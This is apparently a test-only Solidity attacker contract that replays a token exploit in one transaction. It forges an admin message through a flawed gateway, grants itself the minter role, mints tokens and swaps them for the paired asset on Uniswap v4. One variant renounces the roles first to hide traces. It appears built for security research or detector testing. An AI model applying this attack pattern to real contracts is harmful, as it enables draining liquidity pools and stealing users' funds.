// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

import {PoolKey} from "@uniswap/v4-core/src/types/PoolKey.sol";
import {Currency} from "@uniswap/v4-core/src/types/Currency.sol";
import {BalanceDelta} from "@uniswap/v4-core/src/types/BalanceDelta.sol";
import {SwapParams} from "@uniswap/v4-core/src/types/PoolOperation.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {ReplayDOT} from "./ReplayDOT.sol";
import {FlawedGateway} from "./FlawedGateway.sol";

/// @dev The one function of Uniswap's deployed `PoolSwapTest` router that the attacker calls. Declared here from its
///      ABI so that no source of that (UNLICENSED) contract is copied or imported into `src/`.
interface ISwapRouter {
    struct TestSettings {
        bool takeClaims;
        bool settleUsingBurn;
    }

    function swap(PoolKey memory key, SwapParams memory params, TestSettings memory testSettings, bytes memory hookData)
        external
        payable
        returns (BalanceDelta delta);
}

/// @title ReplayDOTAttacker
/// @notice TEST-ONLY attacker for the DOT replay. Everything happens in ONE transaction: forge an admin through the
///         flawed gateway, grant itself the minter role, mint, and swap the minted token for the paired asset through
///         the swap router given to the constructor (Plan v3: call the deployed router, never copy it).
contract ReplayDOTAttacker {
    bytes32 internal constant DEFAULT_ADMIN_ROLE = 0x00;
    bytes32 internal constant MINTER_ROLE = keccak256("MINTER_ROLE");
    /// @dev TickMath.MIN_SQRT_PRICE + 1 and MAX_SQRT_PRICE - 1: "no price limit".
    uint160 internal constant MIN_PRICE_LIMIT = 4295128739 + 1;
    uint160 internal constant MAX_PRICE_LIMIT = 1461446703485210103287273052203988822378723970342 - 1;

    ISwapRouter public immutable router;
    ReplayDOT public immutable dot;
    FlawedGateway public immutable gateway;

    constructor(address router_, ReplayDOT dot_, FlawedGateway gateway_) {
        router = ISwapRouter(router_);
        dot = dot_;
        gateway = gateway_;
    }

    /// @notice Replay: forge admin, grant self minter, mint `mintAmount`, swap it all for the paired asset.
    /// @return out The amount of the paired asset received.
    function run(PoolKey calldata key, uint256 mintAmount) external returns (uint256 out) {
        return _attack(key, mintAmount, false);
    }

    /// @notice Replay 1b (restore before the swap): as `run`, but the attacker renounces its minter and admin roles
    ///         BEFORE swapping, so the admin and minter sets are back to the original when the swap runs. Only the
    ///         role-change counter (`controlEpoch`, F0) still shows that anything happened.
    function runRestore(PoolKey calldata key, uint256 mintAmount) external returns (uint256 out) {
        return _attack(key, mintAmount, true);
    }

    function _attack(PoolKey calldata key, uint256 mintAmount, bool restore) internal returns (uint256 out) {
        gateway.handle(abi.encode(DEFAULT_ADMIN_ROLE, address(this))); // forged message: we become admin
        dot.grantRole(MINTER_ROLE, address(this));
        dot.mint(address(this), mintAmount);
        if (restore) {
            dot.renounceRole(MINTER_ROLE, address(this));
            dot.renounceRole(DEFAULT_ADMIN_ROLE, address(this));
        }

        bool dotIsCurrency0 = Currency.unwrap(key.currency0) == address(dot);
        IERC20 paired = IERC20(Currency.unwrap(dotIsCurrency0 ? key.currency1 : key.currency0));
        uint256 before = paired.balanceOf(address(this));
        require(dot.approve(address(router), type(uint256).max), "approve failed");
        BalanceDelta delta = router.swap(
            key,
            SwapParams({
                zeroForOne: dotIsCurrency0,
                // forge-lint: disable-next-line(unsafe-typecast)
                amountSpecified: -int256(mintAmount), // test-chosen amounts are far below 2^255
                sqrtPriceLimitX96: dotIsCurrency0 ? MIN_PRICE_LIMIT : MAX_PRICE_LIMIT
            }),
            ISwapRouter.TestSettings({takeClaims: false, settleUsingBurn: false}),
            ""
        );
        delta; // the paired-asset amount is read from the balance instead
        out = paired.balanceOf(address(this)) - before;
    }
}
